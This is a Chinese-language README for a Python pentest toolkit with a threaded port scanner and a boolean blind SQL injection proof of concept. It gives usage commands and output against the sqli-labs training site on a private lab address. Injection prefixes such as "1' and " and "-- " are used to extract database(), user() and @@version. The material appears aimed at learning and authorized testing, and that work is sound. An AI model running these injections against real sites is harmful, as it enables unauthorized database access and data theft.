# SEC-Tools · 渗透测试小工具集（Python）

把手工流程写成可复用的命令行工具。两个工具均为原创实现，参数化配置、结果可结构化导出，用于授权范围内的安全测试与学习。

## 工具一览

| 工具 | 用途 | 核心点 |
|---|---|---|
| `scan_ports.py` | 多线程 TCP 端口扫描 | `ThreadPoolExecutor` 并发 + 超时控制 + JSON 导出 |
| `sqli_blind.py` | 布尔盲注自动化 PoC | 二分法逐字符还原 + 健康检查 + 参数化闭合符 + JSON 导出 |

## 环境

- Python 3.8+
- 依赖：`requests`（仅 `sqli_blind.py` 需要）

```bash
pip3 install -r requirements.txt
```

## 用法

### 1. 端口扫描器

```bash
python3 scan_ports.py 192.168.159.129 1 1000 -o ports.json
```

```
[+] 192.168.159.129:22 open
[+] 192.168.159.129:80 open

[*] 扫描完成: 1000 个端口, 开放 2 个, 用时 0.28s
[*] JSON 已导出: ports.json
```

参数：

| 参数 | 说明 |
|---|---|
| `host` | 目标 IP 或域名 |
| `start` `end` | 端口范围，默认 1–1000 |
| `-o / --json` | 导出 JSON 文件 |
| `-t / --workers` | 并发线程数，默认 200 |

### 2. 布尔盲注 PoC

以 sqli-labs Less-5（单引号布尔盲注）为例：

```bash
python3 sqli_blind.py \
  --url "http://192.168.159.129/sqli-labs/Less-5/" \
  --param id \
  --prefix "1' and " \
  --suffix "-- " \
  --true-mark "You are in" \
  -e "database()" \
  -o less5.json
```

```
[*] 健康检查通过：布尔信道成立（1=1 真 / 1=2 假）
[+] database(): security

[*] 完成: 1 条表达式, 64 次请求, 用时 0.24s
[*] JSON 已导出: less5.json
```

换一关只换闭合符（Less-6 为双引号）：

```bash
python3 sqli_blind.py \
  --url "http://192.168.159.129/sqli-labs/Less-6/" \
  --param id --prefix '1" and ' --suffix "-- " \
  -e "database()"
```

参数：

| 参数 | 说明 |
|---|---|
| `--url` | 注入点 URL |
| `--param` | 参数名，默认 `id` |
| `--method` | `GET` / `POST`，默认 `GET` |
| `--prefix` / `--suffix` | 闭合前缀与注释后缀（按关卡/目标调整） |
| `--true-mark` | 判定“真”的页面特征字符串 |
| `-e / --expr` | 要提取的 SQL 表达式，可多次指定 |
| `-o / --output` | 导出 JSON 文件 |
| `--max-len` | 单条结果最大长度，默认 64 |

可一次提取多条表达式：

```bash
python3 sqli_blind.py --url "http://.../Less-5/" --prefix "1' and " --suffix "-- " \
  -e "database()" -e "user()" -e "@@version"
```

## 设计说明

**健康检查**：正式注入前先发两次请求验证 `1=1` 为真、`1=2` 为假。目标不可达、闭合符写错、`--true-mark` 选错时立刻报错退出（退出码 2），而不是跑完输出空串。

**二分法**：可打印 ASCII 范围 32–126，二分为固定 7 次请求/字符；10 字符的结果约 70 次请求。脚本统计 `requests` 字段写入 JSON。

**参数化**：URL、参数名、请求方法、闭合符、页面标记、提取表达式全部来自命令行，同一份代码可打不同注入点。

**JSON 导出**：包含目标元信息、起止时间、耗时、请求次数、逐条结果（expr / length / value），便于后续汇总或生成报告。

## 目录

```
.
├── README.md
├── requirements.txt
├── scan_ports.py
├── sqli_blind.py
└── examples/
    ├── ports.json       # 扫描器 JSON 输出样例
    └── less5.json       # 盲注 PoC JSON 输出样例
```

## 免责声明

仅用于**已获授权**的安全测试与教学靶场（如 sqli-labs）。请勿用于未经授权的任何系统。
